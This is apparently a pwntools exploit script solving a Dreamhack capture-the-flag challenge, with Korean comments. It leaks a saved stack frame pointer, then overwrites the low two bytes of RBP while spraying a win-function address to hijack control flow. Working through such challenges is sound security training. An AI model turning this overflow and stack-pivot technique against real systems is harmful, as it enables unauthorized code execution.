from pwn import *

#p = process('./msnw')
p = remote('host8.dreamhack.games', 10321)

# Win 함수 주소
win_addr = 0x40135b

# Stack Leak
p.sendafter(b':', b'A' * 0x130)

# 'A' 304개를 지나서 출력되는 스택 주소(SFP)를 읽어온다.
p.recvuntil(b'A' * 0x130)
leak = u64(p.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
log.info(f"Leaked SFP: {hex(leak)}")

# Fake Stack & RBP 조작
# 0x330은 서버 환경에 따른 buf와 SFP 사이의 offset이다.
# 하위 2바이트만 변조하기 위해 0xffff로 비트마스킹한다.
sfp_to_overwrite = (leak - 0x330) & 0xffff

# Payload 구성:
# Win 주소로 스택을 도배(304바이트) + 조작할 RBP 하위 2바이트(2바이트)
# 총 306바이트(0x132)로 read 함수의 제한에 딱 맞춘다.
payload = p64(win_addr) * 38 + p16(sfp_to_overwrite)

p.sendafter(b':', payload)

p.interactive()
